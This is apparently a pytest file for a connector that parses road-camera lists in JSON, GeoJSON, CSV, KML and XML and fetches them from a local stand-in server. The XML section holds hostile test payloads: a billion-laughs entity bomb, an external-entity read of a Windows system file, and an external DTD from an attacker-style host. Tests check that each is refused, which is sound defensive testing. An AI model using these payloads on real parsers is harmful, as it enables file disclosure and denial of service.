"""The generic list connector, on hand-made samples of each format.

Nothing here touches the network: reading is tested on bytes, downloading
against a stand-in server on this machine. Every camera and host is invented.
"""

import json
import time
from dataclasses import replace

import aiohttp
import pytest
from aiohttp import web

from engine import PLAIN_USER_AGENT
from engine.cameras import generic
from engine.cameras.base import Busy, SourceError
from engine.cameras.generic import GenericSource, parse_xml


def source(**changes) -> GenericSource:
    description = {
        "id": "xx", "label": "Test cameras", "credit": "Test Roads Agency", "licence": "CC BY 4.0",
        "hosts": ["api.example.org", "img.example.org"], "media_hosts": ["img.example.org"],
        "urls": ["https://api.example.org/cameras"],
        "format": "json", "records": "cameras",
        "fields": {"id": "id", "name": "name", "lat": "lat", "lon": "lon",
                   "url": "https://img.example.org/{id}.jpg"},
        "kind": "road", "mode": "image", "refresh_s": 300,
    }
    description.update(changes)
    return GenericSource(description)


# ------------------------------------------------------------------- JSON

JSON_SAMPLE = json.dumps({"updated": "2026-12-01", "cameras": [
    {"id": "A1", "name": "North bridge", "lat": 60.10, "lon": 24.90, "status": "TURNED_ON", "dir": "N"},
    {"id": 7, "name": "  Harbour\troad ", "lat": "60.20", "lon": "24,95", "status": "TURNED_ON"},   # numbers as text
    {"id": "A3", "name": "Off", "lat": 60.3, "lon": 24.9, "status": "TURNED_OFF"},                   # filtered
    {"id": "A4", "name": "No position", "lat": None, "lon": None, "status": "TURNED_ON"},
    {"name": "No id", "lat": 60.3, "lon": 24.9, "status": "TURNED_ON"},
    {"id": "A6", "lat": 60.4, "lon": 24.9, "status": "TURNED_ON"},                                   # no name
    {"id": "A7", "name": "Null island", "lat": 0, "lon": 0, "status": "TURNED_ON"},
    {"id": "A8", "name": "Off the globe", "lat": 160.0, "lon": 24.9, "status": "TURNED_ON"},
    "not a record", None, 17,
    {"id": "A1", "name": "The same id again", "lat": 61.0, "lon": 25.0, "status": "TURNED_ON"},
]}).encode()


def test_json_with_missing_fields_bad_rows_and_numbers_as_text():
    src = source(filters=[{"field": "status", "equals": "TURNED_ON"}],
                 fields={"id": "id", "name": "name", "lat": "lat", "lon": "lon", "direction": "dir",
                         "url": "https://img.example.org/{id}.jpg", "page": "https://www.example.org/cam?id={id}"})
    cameras = src.read(JSON_SAMPLE)
    assert [camera.id for camera in cameras] == ["c:xx:A1", "c:xx:7", "c:xx:A6"]
    first, second, third = cameras
    assert (first.name, first.lat, first.lon, first.direction) == ("North bridge", 60.1, 24.9, "N")
    assert (first.url, first.page) == ("https://img.example.org/A1.jpg", "https://www.example.org/cam?id=A1")
    assert (first.kind, first.mode, first.refresh_s, first.source) == ("road", "image", 300, "xx")
    assert (second.name, second.lat, second.lon) == ("Harbour road", 60.2, 24.95)
    assert third.name == "Camera"                       # a camera with no name still shows
    assert src.report["records"] == 12 and src.report["cameras"] == 3
    assert src.report["dropped"]["filtered on status"] == 1
    assert src.report["dropped"]["not a record"] == 3


def test_json_list_at_the_top_and_cameras_keyed_by_id():
    top = source(records="")
    assert len(top.read(b'[{"id": "A", "lat": 1.5, "lon": 2.5}]')) == 1
    keyed = source(records="byId", fields={"id": "_key", "lat": "pos.0", "lon": "pos.1",
                                           "url": "https://img.example.org/{_key}/latest.jpg"})
    cameras = keyed.read(b'{"byId": {"Axis-Hill": {"pos": [34.5, -118.25]}, "junk": 5}}')
    assert [(c.id, c.lat, c.lon, c.url) for c in cameras] == [
        ("c:xx:Axis-Hill", 34.5, -118.25, "https://img.example.org/Axis-Hill/latest.jpg")]


@pytest.mark.parametrize("payload", [b"", b"<html>Service unavailable</html>", b'{"cameras": 5}', b"[" * 100000])
def test_an_answer_that_is_not_the_list_is_an_error_not_an_empty_list(payload):
    with pytest.raises(SourceError):
        source().read(payload)


def test_templates_are_made_safe_and_need_every_value():
    src = source(fields={"id": "id", "lat": "lat", "lon": "lon",
                         "url": "https://img.example.org/{folder}/{id}.jpg"})
    cameras = src.read(json.dumps({"cameras": [
        {"id": "a b/../c", "folder": "north", "lat": 1.5, "lon": 2.5},
        {"id": "no-folder", "lat": 1.5, "lon": 2.5},
    ]}).encode())
    assert [camera.url for camera in cameras] == ["https://img.example.org/north/a%20b%2F..%2Fc.jpg"]
    assert src.report["dropped"] == {"no picture address": 1}


def test_field_forms_fixed_text_first_of_several_and_a_pattern():
    src = source(fields={"id": "id", "lat": "lat", "lon": "lon",
                         "name": ["title", "street", "=Unnamed camera"],
                         "extra": "=Daylight only",
                         "url": {"from": "html", "regex": r'src="([^"]+)"'}})
    cameras = src.read(json.dumps({"cameras": [
        {"id": 1, "lat": 1.5, "lon": 2.5, "street": "Main St", "html": '<img src="https://img.example.org/1.jpg">'},
        {"id": 2, "lat": 1.5, "lon": 2.5, "html": '<img src="https://img.example.org/2.jpg">'},
        {"id": 3, "lat": 1.5, "lon": 2.5, "html": "no picture here"},
    ]}).encode())
    assert [(c.name, c.extra, c.url) for c in cameras] == [
        ("Main St", "Daylight only", "https://img.example.org/1.jpg"),
        ("Unnamed camera", "Daylight only", "https://img.example.org/2.jpg")]


def test_pictures_on_a_host_the_source_did_not_declare_are_dropped():
    src = source(fields={"id": "id", "lat": "lat", "lon": "lon", "url": "image"})
    cameras = src.read(json.dumps({"cameras": [
        {"id": 1, "lat": 1.5, "lon": 2.5, "image": "https://img.example.org/1.jpg"},
        {"id": 2, "lat": 1.5, "lon": 2.5, "image": "https://tracker.example.net/2.jpg"},
        {"id": 3, "lat": 1.5, "lon": 2.5, "image": "http://192.168.0.9/3.jpg"},
        {"id": 4, "lat": 1.5, "lon": 2.5, "image": "https://admin:admin@img.example.org/4.jpg"},
    ]}).encode())
    assert [camera.id for camera in cameras] == ["c:xx:1"]


def test_filters():
    now = time.time()
    rows = {"cameras": [
        {"id": "fresh-iso", "lat": 1.5, "lon": 2.5, "seen": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime(now - 60)),
         "on": True, "type": "road"},
        {"id": "fresh-ms", "lat": 1.5, "lon": 2.5, "seen": int((now - 60) * 1000), "on": "true", "type": "tunnel"},
        {"id": "old", "lat": 1.5, "lon": 2.5, "seen": int(now - 86400), "on": True, "type": "road"},
        {"id": "no-time", "lat": 1.5, "lon": 2.5, "on": True, "type": "road"},
        {"id": "off", "lat": 1.5, "lon": 2.5, "seen": int(now), "on": False, "type": "road"},
        {"id": "private", "lat": 1.5, "lon": 2.5, "seen": int(now), "on": True, "type": "enforcement"},
    ]}
    def ids(filters):
        return [c.id[5:] for c in source(filters=filters).read(json.dumps(rows).encode())]
    assert ids([{"field": "seen", "max_age_s": 3600}]) == ["fresh-iso", "fresh-ms", "off", "private"]
    assert ids([{"field": "on", "equals": True}]) == ["fresh-iso", "fresh-ms", "old", "no-time", "private"]
    assert ids([{"field": "type", "in": ["road", "tunnel"]}, {"field": "on", "not_equals": False}]) == [
        "fresh-iso", "fresh-ms", "old", "no-time"]
    assert ids([{"field": "type", "not_in": ["enforcement"]}, {"field": "seen", "present": True}]) == [
        "fresh-iso", "fresh-ms", "old", "off"]
    assert ids([{"field": "seen", "present": False}]) == ["no-time"]
    assert ids([{"field": "id", "matches": "^fresh-"}]) == ["fresh-iso", "fresh-ms"]


def test_tidy_has_the_last_word_and_a_slip_in_it_costs_one_camera():
    def tidy(camera, record, sub):
        if record["id"] == "drop":
            return None
        if record["id"] == "slip":
            raise KeyError("oops")
        return replace(camera, kind="port", name=camera.name.upper())
    cameras = source(tidy=tidy).read(json.dumps({"cameras": [
        {"id": "keep", "name": "quay", "lat": 1.5, "lon": 2.5}, {"id": "drop", "lat": 1.5, "lon": 2.5},
        {"id": "slip", "lat": 1.5, "lon": 2.5}]}).encode())
    assert [(c.id, c.kind, c.name) for c in cameras] == [("c:xx:keep", "port", "QUAY")]


def test_the_camera_cap_holds():
    rows = {"cameras": [{"id": n, "lat": 1.5, "lon": 2.5} for n in range(50)]}
    assert len(source(max_cameras=10).read(json.dumps(rows).encode())) == 10


# ---------------------------------------------------------------- GeoJSON

GEOJSON_SAMPLE = json.dumps({"type": "FeatureCollection", "features": [
    {"type": "Feature", "geometry": {"type": "Point", "coordinates": [-79.38, 43.65]},
     "properties": {"REC_ID": 8001, "MAINROAD": "KING ST", "CROSSROAD": "BAY ST", "IMAGEURL": "https://img.example.org/loc8001.jpg"}},
    {"type": "Feature", "geometry": {"type": "Point", "coordinates": ["-79.40", "43.66", 0.0]},      # text, with a height
     "properties": {"REC_ID": 8002.0, "MAINROAD": "QUEEN ST", "IMAGEURL": "https://img.example.org/loc8002.jpg"}},
    {"type": "Feature", "geometry": None,                                                             # no geometry
     "properties": {"REC_ID": 8003, "MAINROAD": "LOST ST", "IMAGEURL": "https://img.example.org/loc8003.jpg"}},
    {"type": "Feature", "geometry": {"type": "LineString", "coordinates": [[-79.4, 43.6], [-79.5, 43.7]]},
     "properties": {"REC_ID": 8004, "IMAGEURL": "https://img.example.org/loc8004.jpg"}},
    {"type": "Feature", "geometry": {"type": "Point", "coordinates": [43.67, -79.41]},                # lat and lon swapped
     "properties": {"REC_ID": 8005, "MAINROAD": "SWAPPED AVE", "IMAGEURL": "https://img.example.org/loc8005.jpg"}},
    {"type": "Feature", "geometry": {"type": "Point", "coordinates": [2.35, 48.85]},                  # not in this city at all
     "properties": {"REC_ID": 8006, "MAINROAD": "RUE DE PARIS", "IMAGEURL": "https://img.example.org/loc8006.jpg"}},
]}).encode()


def test_geojson_knows_where_its_coordinates_are_and_bounds_fix_a_swap():
    src = source(format="geojson", records="features", bounds=[-80.0, 43.0, -79.0, 44.0],
                 fields={"id": "properties.REC_ID", "url": "properties.IMAGEURL",
                         "name": ["{properties.MAINROAD} / {properties.CROSSROAD}", "properties.MAINROAD"]})
    cameras = src.read(GEOJSON_SAMPLE)
    assert [(c.id, c.name, c.lat, c.lon) for c in cameras] == [
        ("c:xx:8001", "KING ST / BAY ST", 43.65, -79.38),
        ("c:xx:8002", "QUEEN ST", 43.66, -79.4),
        ("c:xx:8005", "SWAPPED AVE", 43.67, -79.41),
    ]
    assert src.report["dropped"] == {"no position": 2, "outside the source's area": 1}


def test_one_camera_per_item_of_a_list_inside_a_record():
    sample = json.dumps({"features": [
        {"geometry": {"type": "Point", "coordinates": [24.0, 60.0]},
         "properties": {"name": "Station", "views": [{"id": "S1-1", "ok": True}, {"id": "S1-2", "ok": False}, "junk"]}},
        {"geometry": {"type": "Point", "coordinates": [25.0, 61.0]}, "properties": {"name": "Empty", "views": []}},
        {"geometry": {"type": "Point", "coordinates": [26.0, 62.0]}, "properties": {"name": "None"}},
    ]}).encode()
    src = source(format="geojson", records="features", each="properties.views", filters=[{"field": "sub.ok", "equals": True}],
                 fields={"id": "sub.id", "name": "properties.name", "url": "https://img.example.org/{sub.id}.jpg"})
    cameras = src.read(sample)
    assert [(c.id, c.name, c.lat, c.url) for c in cameras] == [
        ("c:xx:S1-1", "Station", 60.0, "https://img.example.org/S1-1.jpg")]
    assert src.report["dropped"]["nothing in properties.views"] == 2


def test_coordinates_as_a_pair_in_either_order_as_a_list_or_as_text():
    rows = json.dumps({"cameras": [
        {"id": 1, "where": [43.65, -79.38]}, {"id": 2, "where": "43.66, -79.40"},
        {"id": 3, "where": "43,67 -79,41"}, {"id": 4, "where": "nowhere"}, {"id": 5, "where": [1]}]}).encode()
    src = source(coord_order="latlon", fields={"id": "id", "coords": "where", "url": "https://img.example.org/{id}.jpg"})
    assert [(c.lat, c.lon) for c in src.read(rows)] == [(43.65, -79.38), (43.66, -79.4), (43.67, -79.41)]
    src = source(fields={"id": "id", "coords": "where", "url": "https://img.example.org/{id}.jpg"})   # lonlat
    assert [(c.lat, c.lon) for c in src.read(b'{"cameras": [{"id": 1, "where": [-79.38, 43.65]}]}')] == [(43.65, -79.38)]


# -------------------------------------------------------------------- CSV

CSV_SAMPLE = (
    "\ufeffid, name ,latitude,longitude,caption,isOn\r\n"                     # a byte-order mark, spaces in the names
    '2,"Bridge, north side",49.2827,-123.1207,"Looking ""north""",TRUE\r\n'
    "5,Tunnel,49.3,-123.2,,FALSE\r\n"
    "6,Short row,49.4\r\n"                                                     # cells missing
    "7,Too,many,cells,in,this,row,here\r\n"                                    # cells to spare
    "\r\n"
    "8,Text position,north,west,x,TRUE\r\n"
    "9,Ferry quay,\"49,5\",\"-123,3\",,TRUE\r\n"                               # decimal commas
).encode("utf-8")


def test_csv_with_quotes_short_rows_and_decimal_commas():
    src = source(format="csv", filters=[{"field": "isOn", "equals": True}],
                 fields={"id": "id", "name": "name", "lat": "latitude", "lon": "longitude",
                         "extra": "caption", "url": "https://img.example.org/{id}.jpg"})
    cameras = src.read(CSV_SAMPLE)
    assert [(c.id, c.name, c.lat, c.lon, c.extra) for c in cameras] == [
        ("c:xx:2", "Bridge, north side", 49.2827, -123.1207, 'Looking "north"'),
        ("c:xx:9", "Ferry quay", 49.5, -123.3, None),
    ]
    assert src.report["records"] == 6
    assert src.report["dropped"] == {"filtered on isOn": 2, "not a record": 1, "no position": 1}


def test_csv_in_another_alphabet_and_with_another_separator():
    latin = "id;name;lat;lon\n1;Cámara Sur;40,4;-3,7\n".encode("latin-1")     # not UTF-8
    cameras = source(format="csv", delimiter=";").read(latin)
    assert [(c.name, c.lat, c.lon) for c in cameras] == [("Cámara Sur", 40.4, -3.7)]


# -------------------------------------------------------------------- KML

KML_SAMPLE = b"""<?xml version="1.0" encoding="UTF-8"?>
<kml xmlns="http://www.opengis.net/kml/2.2">
  <Document>
    <name>Camaras</name>
    <Folder>
      <Placemark id="cam-06301">
        <name>PLAZA MAYOR</name>
        <description><![CDATA[<img src="https://img.example.org/06301.jpg?v=1" width="320"/> Sentido norte]]></description>
        <ExtendedData>
          <Data name="Numero"><value>06301</value></Data>
          <Data name="Sentido"><value>Norte</value></Data>
        </ExtendedData>
        <Point><coordinates>-3.7074,40.4155,0</coordinates></Point>
      </Placemark>
      <Placemark>
        <name>GRAN VIA &amp; ALCALA</name>
        <description>&lt;img src="https://img.example.org/06302.jpg"&gt;</description>
        <ExtendedData><SchemaData schemaUrl="#s"><SimpleData name="Numero">06302</SimpleData></SchemaData></ExtendedData>
        <MultiGeometry><Point><coordinates>
            -3.7010 , 40.4200
        </coordinates></Point></MultiGeometry>
      </Placemark>
      <Placemark>
        <name>NO POINT</name>
        <description><![CDATA[<img src="https://img.example.org/06303.jpg">]]></description>
        <ExtendedData><Data name="Numero"><value>06303</value></Data></ExtendedData>
      </Placemark>
      <Placemark>
        <name>NO PICTURE</name>
        <ExtendedData><Data name="Numero"><value>06304</value></Data></ExtendedData>
        <Point><coordinates>-3.70,40.43,0</coordinates></Point>
      </Placemark>
    </Folder>
  </Document>
</kml>
"""


def test_kml_placemarks_with_the_picture_inside_the_description():
    src = source(format="kml", fields={
        "id": ["data.Numero", "id"], "name": "name", "direction": "data.Sentido",
        "url": {"from": "description", "regex": r'src="([^"]+)"'}})
    cameras = src.read(KML_SAMPLE)
    assert [(c.id, c.name, c.lat, c.lon, c.url, c.direction) for c in cameras] == [
        ("c:xx:06301", "PLAZA MAYOR", 40.4155, -3.7074, "https://img.example.org/06301.jpg?v=1", "Norte"),
        ("c:xx:06302", "GRAN VIA & ALCALA", 40.42, -3.701, "https://img.example.org/06302.jpg", None),
    ]
    assert src.report["dropped"] == {"no position": 1, "no picture address": 1}
    # The id of the Placemark itself can be used too.
    by_mark = source(format="kml", fields={"id": "id", "url": "https://img.example.org/{data.Numero}.jpg"})
    assert [c.id for c in by_mark.read(KML_SAMPLE)] == ["c:xx:cam-06301"]


# -------------------------------------------------------------------- XML

XML_SAMPLE = b"""<?xml version="1.0" encoding="utf-8"?>
<image-list xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance">
  <image>
    <key>H429F</key><region>Hong Kong Island</region>
    <description>Connaught Road Central near Exchange Square</description>
    <latitude>22.28412</latitude><longitude>114.15862</longitude>
    <url>https://img.example.org/H429F.JPG</url>
  </image>
  <image>
    <key>K107F</key><region>Kowloon</region><description>Cross Harbour Tunnel</description>
    <latitude>not known</latitude><longitude>114.18</longitude><url>https://img.example.org/K107F.JPG</url>
  </image>
  <image><key>K108F</key><latitude>22.31</latitude><longitude>114.17</longitude></image>
  <image>broken</image>
</image-list>
"""

# The same idea in the nested, namespaced style of a DATEX II feed.
DATEX_SAMPLE = b"""<?xml version="1.0" encoding="UTF-8"?>
<d2:payload xmlns:d2="http://datex2.eu/schema/3/d2Payload" xmlns:fse="http://datex2.eu/schema/3/facilities">
  <ns2:device xmlns:ns2="http://datex2.eu/schema/3/devices" id="166047" version="1">
    <ns2:typeOfDevice>camera</ns2:typeOfDevice>
    <ns2:pointLocation><loc:pointByCoordinates xmlns:loc="http://datex2.eu/schema/3/locationReferencing">
      <loc:pointCoordinates><loc:latitude>42.117455</loc:latitude><loc:longitude>-8.6052</loc:longitude></loc:pointCoordinates>
    </loc:pointByCoordinates>
    <loc:roadName xmlns:loc="http://datex2.eu/schema/3/locationReferencing" lang="es">A-55</loc:roadName></ns2:pointLocation>
    <fse:deviceUrl>https://img.example.org/166047.jpg</fse:deviceUrl>
  </ns2:device>
  <ns2:device xmlns:ns2="http://datex2.eu/schema/3/devices" id="166048" version="1">
    <ns2:typeOfDevice>radar</ns2:typeOfDevice>
    <fse:deviceUrl>https://img.example.org/166048.jpg</fse:deviceUrl>
  </ns2:device>
</d2:payload>
"""


def test_flat_xml():
    src = source(format="xml", records="image", fields={
        "id": "key", "name": "description", "extra": "region", "lat": "latitude", "lon": "longitude", "url": "url"})
    cameras = src.read(XML_SAMPLE)
    assert [(c.id, c.name, c.extra, c.lat, c.lon, c.url) for c in cameras] == [
        ("c:xx:H429F", "Connaught Road Central near Exchange Square", "Hong Kong Island",
         22.28412, 114.15862, "https://img.example.org/H429F.JPG")]
    assert src.report["dropped"] == {"no position": 1, "no picture address": 1}


def test_nested_xml_with_namespaces_and_attributes():
    src = source(format="xml", records="device", filters=[{"field": "typeOfDevice", "equals": "camera"}], fields={
        "id": "@id", "name": "pointLocation.roadName",      # an element with an attribute: its text is taken
        "lat": "pointLocation.pointByCoordinates.pointCoordinates.latitude",
        "lon": "pointLocation.pointByCoordinates.pointCoordinates.longitude",
        "url": "deviceUrl"})
    cameras = src.read(DATEX_SAMPLE)
    assert [(c.id, c.name, c.lat, c.lon, c.url) for c in cameras] == [
        ("c:xx:166047", "A-55", 42.117455, -8.6052, "https://img.example.org/166047.jpg")]


def test_xml_is_read_as_plain_dicts():
    tree = parse_xml(b'<a x="1"><b>one</b><b>two</b><c k="v">text</c><d/></a>')
    assert tree == {"a": {"@x": "1", "b": ["one", "two"], "c": {"@k": "v", "#text": "text"}, "d": ""}}


BILLION_LAUGHS = b"""<?xml version="1.0"?>
<!DOCTYPE lolz [<!ENTITY lol "lol"><!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">]>
<image-list><image><key>&lol2;</key></image></image-list>"""
EXTERNAL_ENTITY = b"""<?xml version="1.0"?>
<!DOCTYPE x [<!ENTITY secret SYSTEM "file:///C:/Windows/win.ini">]>
<image-list><image><key>&secret;</key></image></image-list>"""
EXTERNAL_DTD = b"""<?xml version="1.0"?>
<!DOCTYPE x SYSTEM "http://attacker.example.net/evil.dtd"><image-list/>"""


@pytest.mark.parametrize("payload", [BILLION_LAUGHS, EXTERNAL_ENTITY, EXTERNAL_DTD,
                                     b"<a>" * 200 + b"</a>" * 200, b"<a><b></a>", b"not xml at all"])
def test_dangerous_or_broken_xml_is_refused(payload):
    for kind in ("xml", "kml"):
        with pytest.raises(SourceError):
            source(format=kind, records="image").read(payload)


# ---------------------------------------------------------- descriptions


@pytest.mark.parametrize("changes", [
    {"format": "yaml"}, {"urls": []}, {"fields": {"id": "id"}}, {"fields": {"id": "id", "url": "u", "colour": "c"}},
    {"format": "xml", "records": ""}, {"coord_order": "xy"}, {"bounds": [1, 2, 3]},
    {"filters": [{"field": "a"}]}, {"filters": [{"equals": 1}]}, {"tidy": "not a function"},
])
def test_a_slip_in_a_description_is_caught_at_once(changes):
    with pytest.raises(ValueError):
        source(**changes)


def test_a_description_must_say_who_the_source_is():
    with pytest.raises(ValueError, match="credit"):
        GenericSource({"id": "xx", "label": "x", "hosts": [], "format": "json", "kind": "road",
                       "mode": "image", "fields": {}, "urls": ["https://x.example.org"]})


# ------------------------------------------------------------ downloading


class Service:
    """A stand-in for a camera service on this machine. It notes what it was asked."""

    def __init__(self):
        self.asked: list[web.Request] = []
        self.pages: dict[str, list] = {}
        self.fail_with = None
        self.app = web.Application()
        self.app.router.add_get("/cameras", self.cameras)
        self.app.router.add_get("/moved", self.moved)
        self.app.router.add_get("/moved-away", self.moved_away)
        self.app.router.add_get("/huge", self.huge)
        self.app.router.add_get("/paged", self.paged)

    async def cameras(self, request):
        self.asked.append(request)
        if self.fail_with:
            return web.Response(status=self.fail_with, headers={"Retry-After": "1800"})
        return web.json_response({"cameras": [{"id": "A1", "name": "Bridge", "lat": 60.1, "lon": 24.9}]})

    async def moved(self, request):
        self.asked.append(request)
        raise web.HTTPFound("/cameras")

    async def moved_away(self, request):
        self.asked.append(request)
        raise web.HTTPFound("https://elsewhere.example.net/cameras")

    async def huge(self, request):
        self.asked.append(request)
        return web.Response(body=b'{"cameras": [' + b" " * 300_000 + b"]}", content_type="application/json")

    async def paged(self, request):
        self.asked.append(request)
        offset = int(request.query["offset"])
        rows = [{"id": n, "lat": 1.5, "lon": 2.5} for n in range(offset, min(offset + 2, 5))]
        return web.json_response({"cameras": rows})


@pytest.fixture
async def service(aiohttp_server, monkeypatch):
    monkeypatch.setattr(generic, "PAUSE_SECONDS", 0.0)
    stand_in = Service()
    stand_in.server = await aiohttp_server(stand_in.app)
    stand_in.base = f"http://127.0.0.1:{stand_in.server.port}"
    return stand_in


def local(service, path, **changes) -> GenericSource:
    return source(urls=[service.base + path], hosts=["127.0.0.1", "img.example.org"], allow_http=True,
                  headers={"X-Asked-For": "MAATS test"}, **changes)


async def test_fetch_is_polite_and_gives_cameras(service):
    async with aiohttp.ClientSession() as session:
        cameras = await local(service, "/cameras").fetch(session)
    assert [camera.id for camera in cameras] == ["c:xx:A1"]
    (request,) = service.asked
    assert request.headers["User-Agent"] == PLAIN_USER_AGENT
    assert request.headers["X-Asked-For"] == "MAATS test"          # the header the service asks for
    assert "gzip" in request.headers["Accept-Encoding"]
    assert "Cookie" not in request.headers and "Referer" not in request.headers


async def test_a_redirect_is_followed_only_to_a_declared_host(service):
    async with aiohttp.ClientSession() as session:
        assert len(await local(service, "/moved").fetch(session)) == 1
        with pytest.raises(SourceError, match="elsewhere.example.net is not one of"):
            await local(service, "/moved-away").fetch(session)


async def test_an_address_off_the_declared_hosts_is_never_asked(service):
    async with aiohttp.ClientSession() as session:
        with pytest.raises(SourceError, match="not one of this source's hosts"):
            await source(urls=[service.base + "/cameras"], allow_http=True).fetch(session)
        with pytest.raises(SourceError, match="not https"):
            await source(urls=[service.base + "/cameras"], hosts=["127.0.0.1"]).fetch(session)
    assert service.asked == []


async def test_the_download_cap_holds(service):
    async with aiohttp.ClientSession() as session:
        with pytest.raises(SourceError, match="larger than"):
            await local(service, "/huge", max_bytes=100_000).fetch(session)


@pytest.mark.parametrize("status, error", [(429, Busy), (503, Busy), (404, SourceError), (500, SourceError)])
async def test_a_failing_service_is_an_error(service, status, error):
    service.fail_with = status
    async with aiohttp.ClientSession() as session:
        with pytest.raises(error) as caught:
            await local(service, "/cameras").fetch(session)
    if error is Busy:
        assert caught.value.retry_after == 1800


async def test_a_service_that_cannot_be_reached_is_an_error():
    async with aiohttp.ClientSession() as session:
        with pytest.raises(SourceError, match="could not reach"):
            await source(urls=["http://127.0.0.1:9/cameras"], hosts=["127.0.0.1"], allow_http=True).fetch(session)


async def test_paging_stops_at_a_short_or_empty_page(service):
    paging = {"param": "offset", "start": 0, "step": 2, "max_pages": 10}
    async with aiohttp.ClientSession() as session:
        cameras = await local(service, "/paged?f=json", paging=paging).fetch(session)
        assert [camera.id for camera in cameras] == [f"c:xx:{n}" for n in range(5)]
        assert [r.query["offset"] for r in service.asked] == ["0", "2", "4", "6"]     # the empty page ends it
        assert all(r.query["f"] == "json" for r in service.asked)
        service.asked.clear()
        await local(service, "/paged", paging={**paging, "page_size": 2}).fetch(session)
        assert [r.query["offset"] for r in service.asked] == ["0", "2", "4"]          # the short page ends it
        service.asked.clear()
        cameras = await local(service, "/paged", paging={**paging, "max_pages": 2}).fetch(session)
        assert len(cameras) == 4 and len(service.asked) == 2


async def test_a_list_shipped_as_a_file_needs_no_network(tmp_path):
    path = tmp_path / "extract.json"
    path.write_text('{"cameras": [{"id": "w1", "lat": 53.5, "lon": 9.9, "page": "https://www.hafen.example.com/webcam"}]}',
                    encoding="utf-8")
    src = source(urls=[], files=[str(path)], hosts=[], media_hosts=[], mode="link", kind="port",
                 fields={"id": "id", "lat": "lat", "lon": "lon", "url": "page"})
    cameras = await src.fetch(None)                      # no session: nothing is contacted
    assert [(c.id, c.mode, c.kind, c.url) for c in cameras] == [
        ("c:xx:w1", "link", "port", "https://www.hafen.example.com/webcam")]
